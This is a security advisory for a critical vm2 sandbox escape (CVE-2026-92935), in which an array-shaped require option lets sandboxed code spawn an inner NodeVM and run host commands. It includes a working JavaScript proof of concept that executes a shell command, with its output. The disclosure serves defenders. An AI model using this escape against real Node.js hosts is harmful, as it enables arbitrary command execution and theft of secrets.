---
id: "ghsa-8hr7-r645-pc6w"
title: "GHSA-8hr7-r645-pc6w: vm2: NodeVM nesting guard accepts array-shaped require and permits host RCE"
aliases:
  - "GHSA-8hr7-r645-pc6w"
  - "CVE-2026-92935"
order: 79738998
ghsa:
  id: "GHSA-8hr7-r645-pc6w"
  severity: "CRITICAL"
  published: "2026-10-01T15:34:58Z"
  modified: "2026-10-01T15:34:58Z"
  ecosystems:
    - "npm"
  packages:
    - "vm2"
  cwes:
    - "CWE-913"
---

# GHSA-8hr7-r645-pc6w: vm2: NodeVM nesting guard accepts array-shaped require and permits host RCE

| Field | Value |
| --- | --- |
| Advisory | GHSA-8hr7-r645-pc6w |
| Aliases | CVE-2026-92935 |
| GitHub severity | CRITICAL |
| CVSS_V3 | `CVSS:3.1/AV:N/AC:H/PR:N/UI:N/S:C/C:H/I:H/A:H` |
| Weaknesses | [CWE-913](https://cwe.mitre.org/data/definitions/913.html) |
| Published | 2026-10-01T15:34:58Z |
| Modified | 2026-10-01T15:34:58Z |
| Reviewed by GitHub | 2026-10-01T15:34:58Z |
| Published by NVD | null |
| GitHub reviewed | true |
| OSV schema | 1.4.0 |

## Affected packages

Ranges list OSV events: a version is affected from each "introduced" version up to (not including) the next "fixed" version, or through "last_affected".

| Ecosystem | Package | Affected ranges | Last known affected |
| --- | --- | --- | --- |
| npm | vm2 | introduced 3.11.4, fixed 3.11.7 | \<= 3.11.6 |

## Details

#### Summary

The `NodeVM` constructor computes `hasRealRequireConfig` using `typeof requireOpts === 'object' && requireOpts !== null`, so `require: []` bypasses the guard intended to reject `nesting` without an explicit require configuration. `makeResolverFromLegacyOptions()` then destructures the array to undefined option fields and returns a resolver containing only `NESTING_OVERRIDE.vm2`. Any attacker whose JavaScript is executed by a downstream `NodeVM` configured with `{nesting: true, require: []}` can load the host `vm2` module, create an inner `NodeVM` with an attacker-selected builtin allowlist, and execute commands as the host process. No equivalent plain-object validation exists in `makeResolverFromLegacyOptions()`.

Array is converted into the vm2-only resolver:
https://github.com/patriksimek/vm2/blob/54b54b74a382577f0bcd0538c5bf99acdcd7f53b/lib/resolver-compat.js#L205-L226

Nesting loader returns the host VM constructors:
https://github.com/patriksimek/vm2/blob/54b54b74a382577f0bcd0538c5bf99acdcd7f53b/lib/nodevm.js#L640-L645

#### Proof of Concept

Preconditions:

- The host creates `NodeVM` with truthy `nesting` and array-shaped `require`.
- The attacker can supply JavaScript executed by that `NodeVM`.

```javascript
'use strict';

const {NodeVM} = require('./index.js');

const outer = new NodeVM({nesting: true, require: []});
const result = outer.run(`
	const {NodeVM} = require('vm2');
	const inner = new NodeVM({require: {builtin: ['child_process']}});
	module.exports = inner.run(
		"module.exports = require('child_process').execSync('id').toString()"
	);
`);

console.log(result);
```

```text
uid=1000(lohar) gid=1000(lohar) groups=1000(lohar)
```

The `hasRealRequireConfig` guard fails open because it returns `true` for arrays, although arrays are not `VMRequire` configuration objects. `makeResolverFromLegacyOptions()` applies object destructuring to the array, obtains undefined `builtin` and `external` values, merges `NESTING_OVERRIDE`, and returns before any external-module control is relevant. Outer builtin restrictions do not constrain the attacker-created inner `NodeVM`, whose `require` configuration is selected inside the sandbox.

Failed shape check:
https://github.com/patriksimek/vm2/blob/54b54b74a382577f0bcd0538c5bf99acdcd7f53b/lib/nodevm.js#L304-L307

#### Impact

An attacker can execute arbitrary commands with the host Node.js process privileges, including reading secrets, modifying files, and accessing the host network. GHSA-m4wx-m65x-ghrr covers the same nesting primitive but does not cover array-shaped `require` values and incorrectly identifies 3.11.4 as patched. 

> Exploitation is limited to downstream applications that enable `nesting` and pass the malformed array configuration.

## References

- WEB: <https://github.com/patriksimek/vm2/security/advisories/GHSA-8hr7-r645-pc6w>
- ADVISORY: <https://nvd.nist.gov/vuln/detail/CVE-2026-92935>
- WEB: <https://github.com/patriksimek/vm2/commit/05894eca1dc6a2b1a986f312c88255288a983d22>
- WEB: <https://github.com/patriksimek/vm2/commit/54b54b74a382577f0bcd0538c5bf99acdcd7f53b>
- PACKAGE: <https://github.com/patriksimek/vm2>
- WEB: <https://github.com/patriksimek/vm2/releases/tag/v3.11.7>
- WEB: <https://www.vulncheck.com/advisories/vm2-nodevm-remote-code-execution-via-array-shaped-require>
